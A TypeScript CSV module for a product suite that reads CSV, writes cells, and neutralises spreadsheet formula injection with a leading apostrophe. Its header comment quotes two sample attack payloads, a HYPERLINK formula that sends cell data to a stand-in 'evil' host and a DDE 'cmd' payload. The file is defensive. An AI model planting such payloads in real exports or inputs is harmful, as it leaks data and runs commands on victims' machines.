/**
 * CSV for the suite: one reader and one cell writer, with one rule about formulas. Six products had their own
 * parser or escaper, and three different answers to "what does a spreadsheet run": Pampas prefixed every leading
 * `+` and `-` (so every exported phone number carried a stray apostrophe), Fennec and Cape exempted a phone number,
 * and Cape's report export guarded only text. The rule below is the one they all follow now.
 *
 * **Formula injection (CSV injection).** Excel, Sheets and LibreOffice run a cell that opens with `=`, `+`, `-` or
 * `@` as a formula, and a tab or CR in front of one does not stop them. Exported values come from forms, emails,
 * scrapes and uploads, so `=HYPERLINK("https://evil/?"&A1)` or `+cmd|' /C calc'!A0` typed by an outsider runs on
 * the machine of whoever opens the export. {@link csvCell} writes a leading `'` in front of such a cell, which every
 * spreadsheet shows as text.
 *
 * **The one exemption: a number.** A cell that is `+` or `-` followed only by digits, spaces, `(`, `)`, `.` and `-`
 * (`+971 50 123 4567`, `-12.5`, `+1 (212) 555-0132`) is left alone. It holds no letter, so no function name, no cell
 * reference and no DDE target (`|`, `!`) can be in it; the worst a spreadsheet can do is arithmetic on it. Guarding
 * it would put an apostrophe through every phone column and break a round trip, for a threat that is not there.
 * `=` and `@` are never exempt: `=1+1` is a formula a person typed, and is shown as typed.
 */

/** Characters that start a formula when they lead a cell. */
const FORMULA_LEADER = /^[=+\-@\t\r]/;
/** `+` or `-` then only digits and phone punctuation: a number, which cannot reference or call anything. */
const PLAIN_NUMBER = /^[+-][\d\s().-]*$/;

/** True when a spreadsheet would run this text as a formula. */
export function isCsvFormula(text: string): boolean {
  return FORMULA_LEADER.test(text) && !PLAIN_NUMBER.test(text);
}

/** `text` as a spreadsheet will show it, never run it: a leading `'` in front of a formula, else unchanged. */
export function guardCsvFormula(text: string): string {
  return isCsvFormula(text) ? `'${text}` : text;
}

/**
 * Undo {@link guardCsvFormula} on a cell read back in, so an export re-imported is not one apostrophe longer each
 * time. It strips only an apostrophe in front of a formula leader, the shape the guard writes; a value that really
 * begins with an apostrophe (`'tis`) is kept.
 */
export function unguardCsvFormula(text: string): string {
  return /^'[=+\-@\t\r]/.test(text) ? text.slice(1) : text;
}

export interface CsvCellOptions {
  /**
   * `needed` (the default): quote only a cell holding a quote, the delimiter, CR or LF (RFC 4180). `always`: quote
   * every cell.
   */
  quote?: "needed" | "always";
  /** The separator the cell is written for; default `,`. */
  delimiter?: string;
}

/**
 * One cell, ready to join: null and undefined are empty, an object is its JSON, anything else its string; then the
 * formula guard; then RFC 4180 quoting, with embedded quotes doubled.
 */
export function csvCell(value: unknown, opts: CsvCellOptions = {}): string {
  const raw = value === null || value === undefined ? "" : typeof value === "object" ? JSON.stringify(value) : String(value);
  const text = guardCsvFormula(raw);
  const delimiter = opts.delimiter ?? ",";
  const quote = opts.quote === "always" || /["\r\n]/.test(text) || text.includes(delimiter);
  return quote ? `"${text.replace(/"/g, '""')}"` : text;
}

/** A row of cells joined by the delimiter, no line ending. */
export function csvLine(values: readonly unknown[], opts: CsvCellOptions = {}): string {
  return values.map((v) => csvCell(v, opts)).join(opts.delimiter ?? ",");
}

export interface ParseCsvOptions {
  /**
   * `,` (the default), `;`, a tab, or `auto`: whichever of the two the first line holds more of, for a spreadsheet saved
   * in a locale whose list separator is `;`.
   */
  delimiter?: "," | ";" | "\t" | "auto";
  /** Keep a line with nothing in it as a row (a preview drawing the file as it is). Default: dropped. */
  keepBlankRows?: boolean;
}

/**
 * RFC 4180 rows: quoted fields may hold the delimiter, doubled quotes and line breaks; CRLF, LF or CR end a row; a
 * leading byte-order mark is dropped. A quote opens a quoted field only at the very start of one: elsewhere it is a
 * literal character, as in every spreadsheet, so one stray inch mark (`Needs 6" clearance`) cannot swallow every
 * row after it. Cells are returned as written: no trimming, and no formula guard undone (that is
 * {@link unguardCsvFormula}, for an importer that reads its own exports).
 */
export function parseCsv(text: string, opts: ParseCsvOptions = {}): string[][] {
  const src = text.charCodeAt(0) === 0xfeff ? text.slice(1) : text;
  let delimiter: string = opts.delimiter ?? ",";
  if (delimiter === "auto") {
    const firstLine = src.slice(0, src.indexOf("\n") + 1 || src.length);
    delimiter = (firstLine.match(/;/g)?.length ?? 0) > (firstLine.match(/,/g)?.length ?? 0) ? ";" : ",";
  }
  const keep = (row: string[]) => opts.keepBlankRows || row.some((f) => f.trim() !== "");

  const rows: string[][] = [];
  let row: string[] = [];
  let field = "";
  let quoted = false;
  for (let i = 0; i < src.length; i++) {
    const c = src[i];
    if (quoted) {
      if (c === '"' && src[i + 1] === '"') {
        field += '"';
        i++;
      } else if (c === '"') quoted = false;
      else field += c;
    } else if (c === '"' && field === "") quoted = true;
    else if (c === delimiter) {
      row.push(field);
      field = "";
    } else if (c === "\n" || c === "\r") {
      if (c === "\r" && src[i + 1] === "\n") i++;
      row.push(field);
      if (keep(row)) rows.push(row);
      row = [];
      field = "";
    } else field += c;
  }
  if (field !== "" || row.length > 0) {
    row.push(field);
    if (keep(row)) rows.push(row);
  }
  return rows;
}
